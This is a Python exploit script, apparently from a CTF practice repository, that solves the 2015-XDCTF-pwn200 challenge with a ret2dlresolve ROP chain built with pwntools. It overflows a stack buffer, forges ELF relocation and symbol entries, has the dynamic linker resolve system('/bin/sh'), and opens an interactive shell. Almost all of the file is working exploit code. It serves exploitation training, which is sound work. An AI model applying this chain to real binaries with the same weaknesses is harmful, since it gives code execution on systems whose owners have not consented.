#!/usr/bin/env python3
"""ret2dlresolve -- advanced ROP: resolve ``system`` at run time through the
dynamic linker, without any ``system@plt``/``system@got`` in the binary.

Target: 2015-XDCTF-pwn200 (32-bit, NX, Partial RELRO, no canary), the example
used by the ctf-wiki "advanced ROP / ret2dlresolve" chapter.

Idea
----
``vuln()`` performs ``read(0, buf, 0x100)`` into a 0x6c-byte stack buffer.
Partial RELRO keeps ``.got.plt`` writable and the binary still contains a
``read`` PLT stub, so we can:

1. ROP to ``read(0, dlresolve.data_addr, ...)`` and write a forged
   ``Elf32_Rel`` + ``Elf32_Sym`` + symbol name ``"system"`` into ``.bss``;
2. return to ``PLT0`` with a relocation index that points at the forged entry;
3. ``ld.so`` resolves ``system`` (writing the resolved address into the fake
   GOT slot), and calls it with our argument ``"/bin/sh"``.

``pwnlib.rop.Ret2dlresolvePayload`` lays out the fake structures; doing it by
hand is described in the report (and the structures are printed with ``--info``).
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from pwn import ELF, ROP, Ret2dlresolvePayload, context, flat  # noqa: E402

from common import pwnkit, targets  # noqa: E402

NAME = "ret2dlresolve"
T = targets.CHALLENGES[NAME]
BIN = targets.binary(NAME)
OFFSET = T["offset"]          # 0x70
DL_OFFSET = 0x100             # second read() drops the fake structures here


def _build(elf: ELF):
    rop = ROP(elf)
    dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
    rop.read(0, dlresolve.data_addr)
    rop.ret2dlresolve(dlresolve)
    chain = rop.chain()
    payload = flat({OFFSET: chain, DL_OFFSET: dlresolve.payload})
    return dlresolve, chain, payload


def build_payload(elf: ELF | None = None) -> bytes:
    if elf is None:
        elf = ELF(str(BIN), checksec=False)
    return _build(elf)[2]


def exploit(io, elf: ELF) -> None:
    from pwn import log

    dlresolve, chain, payload = _build(elf)
    log.info(f"fake structures will be read into {dlresolve.data_addr:#x}, "
             f"reloc_index={dlresolve.reloc_index}")
    io.sendline(payload)
    io.interactive()


def main() -> int:
    args = pwnkit.parse_args()
    elf = pwnkit.prepare(BIN, args)
    if args.payload_out:
        pwnkit.dump_payload(args.payload_out, build_payload(elf))
        return 0
    io = pwnkit.start(BIN, args)
    exploit(io, elf)
    return 0


if __name__ == "__main__":
    sys.exit(main())
